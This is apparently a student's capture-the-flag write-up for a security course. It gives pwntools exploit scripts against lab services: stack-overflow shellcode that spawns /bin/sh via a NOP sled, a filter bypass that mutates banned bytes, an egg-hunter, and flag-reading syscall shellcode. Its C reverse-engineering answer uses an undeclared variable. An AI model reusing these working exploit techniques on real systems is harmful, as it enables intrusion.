# re1.png / re.c

## General overview of problems faced

- noticing that this is a loop structure
- knowing how to represent the test instruction in c, as it checks if the result is equal to 0.
- knowing the arguments order for printf, where rdi ("%d\n") came first then esi (counter).

## Script/Command used

```c
#include <stdio.h>

int main(int argc, char **argv) {
	int counter = 0;

	while (i <= 9) {
		if ((i & 1) == 0) {
			printf("%d\n", i);
		}
		i += 1;
	}

	return 1;
}
```

# simple

## General overview of problems faced

- learning how to write assembly instructions to perform read and write syscalls
- trail and error for the size of the buf to store the flag

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "3003"
local = "./simple"

# p = process(local)
p = remote(host, port)
context.arch = "amd64"

payload = asm("""
							xor rax, rax
							mov rdi, 1000
							sub rsp, 100
							mov rsi, rsp
							mov rdx, 100
							syscall

							mov rdx, rax
							mov rdi, 1
							mov rsi, rsp
							mov rax, 1
							syscall

""")

p.sendlineafter(b"shellcode:", payload)
p.interactive()

```

# shellz

## General overview of problems faced

- Understanding how to start a shell environment through execve syscall
- How to perform NOPsLED so that it lands exactly at the start of my shellcode to execute it.
- learning how to use ljust or rjust and the appropriate one for my scenario. Using ljust in my shellcode will make the actual shellcode to be on the leftmost side since there's a random spot in the first 500 bytes of our buffer from the leaked stack address.
- the program leaks the stack address that points to a random spot in the first 500 bytes of our buffer which means we should fill (at least) those bytes up with nops.
- knowing that 0x90 is the opcode for NOP
- ensuring that the buffer and the old RBP is overflown then have the RIP to point to the stack so we can execute the shellcode

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "3002"
local = "./shellz"

# p = process(local)
p = remote(host, port)
context.arch = "amd64"

p.recvuntil(b'address: ')
ext = p.recvline().strip()
log.info(f"{ext}")
leak = int(ext, 16)
log.info(f"{hex(leak)}")

binsh = u64(b'/bin/sh\x00')

shellcode = asm(f"""
							mov rax, {binsh}
							push rax

							mov rax, 0x3b
							mov rdi, rsp
							mov rsi, 0
							mov rdx, 0
							syscall
""")
buffer_size = 0x2000 + 8
payload = shellcode.rjust(buffer_size, b'\x90') + p64(leak)

p.sendline(payload)
p.interactive()

```

# waf

## General overview of problems faced

- knowing there's a banned list of characters, which the program only bans the first 8 bytes/characters of the list
- understanding that i need to push some execve string that only the banned characters are replaced temporary with valid characters.
- mutate those temporary valid characters to the intended characters after the execve string is pushed onto the stack.
- using ljust or rjust doesn't matter to pad the remaining bytes since there's no randomize buffer location this time.
- ensuring that the buffer and the old RBP is overflown then have the RIP to point to the stack so we can execute the shellcode

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "3004"
local = "./waf"

# p = process(local)
p = remote(host, port)
context.arch = "amd64"

p.recvuntil(b'is: ')
ext = p.recvline().strip()
leak = int(ext, 16)
log.info(f"{hex(leak)}")

binsh = u64(b'/\x31in/s\x34\x00')

shellcode = asm(f"""
							mov rax, {binsh}
							push rax

							add byte ptr [rsp + 1], 0x31
							add byte ptr [rsp + 6], 0x34

							mov rax, 0x3b
							mov rdi, rsp
							mov rsi, 0
							mov rdx, 0
							syscall
""")
buffer_size = 0x110 + 8
payload = shellcode.ljust(buffer_size, b'\x90') + p64(leak)

p.sendline(payload)
p.interactive()

```

# find-me

## General overview of problems faced

- understanding the amount of bytes are used for each instruction
- learning various instructions that can optimise the shellcode as I initially did a generic simple way of using cmp to check the strings, then followed by an add instruction to increment the leaked pointer. (the generic way is provided in comments).
- I got a hint to solve find-me where the hint was to look through the lecture slides for special instructions and expand on them. I stumbled and remember the lecturer talking about stosq, so i did a deeper research and found out a whole new world of optimized instructions that performs the cmp and add, in just 2 bytes, called scasq. This made it to find in exactly 27 bytes.
- Everything after is the same as simple ctf, where we would read from fd1000 and then write out the flag to stdout.

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "3001"
local = "./find-me"

# p = process(local)
p = remote(host, port)
context.arch = "amd64"

p.recvuntil(b'new stack ')
ext = p.recvline().strip()
leak = int(ext, 16)
log.info(f'{hex(leak)}')

tags = b'lxxllxxl'
tag = u64(tags)
log.info(f'{hex(tag)}')

# shellcode1 = asm(f"""
# 								 mov r10, {leak}
# 								 mov r11, {tag}

# 								 .loop:
# 								 cmp [r10], r11d
# 								 je .win
# 								 add r10, 4
# 								 jmp .loop

# 								 .win:
# 								 jmp r10
# """)

shellcode1 = asm(f"""
    movabs rdi, {leak}
    movabs rax, {tag}
    cld
.loop:
    scasq
    jne .loop
    jmp rdi
""")

print(f"Shellcode length: {len(shellcode1)} bytes")
p.sendlineafter(b"smallbuf shellcode", shellcode1)

shellcode2 = asm(f"""
									mov rax, 0
									mov rdi, 1000
									sub rsp, 100
									mov rsi, rsp
									mov rdx, 100
									syscall

									mov rdx, rax
									mov rdi, 1
									mov rsi, rsp
									mov rax, 1
									syscall
""")

print(f"Shellcode length: {len(shellcode2)} bytes")

p.sendlineafter(b"bigbuf shellcode:", tags + shellcode2)

p.interactive()
```
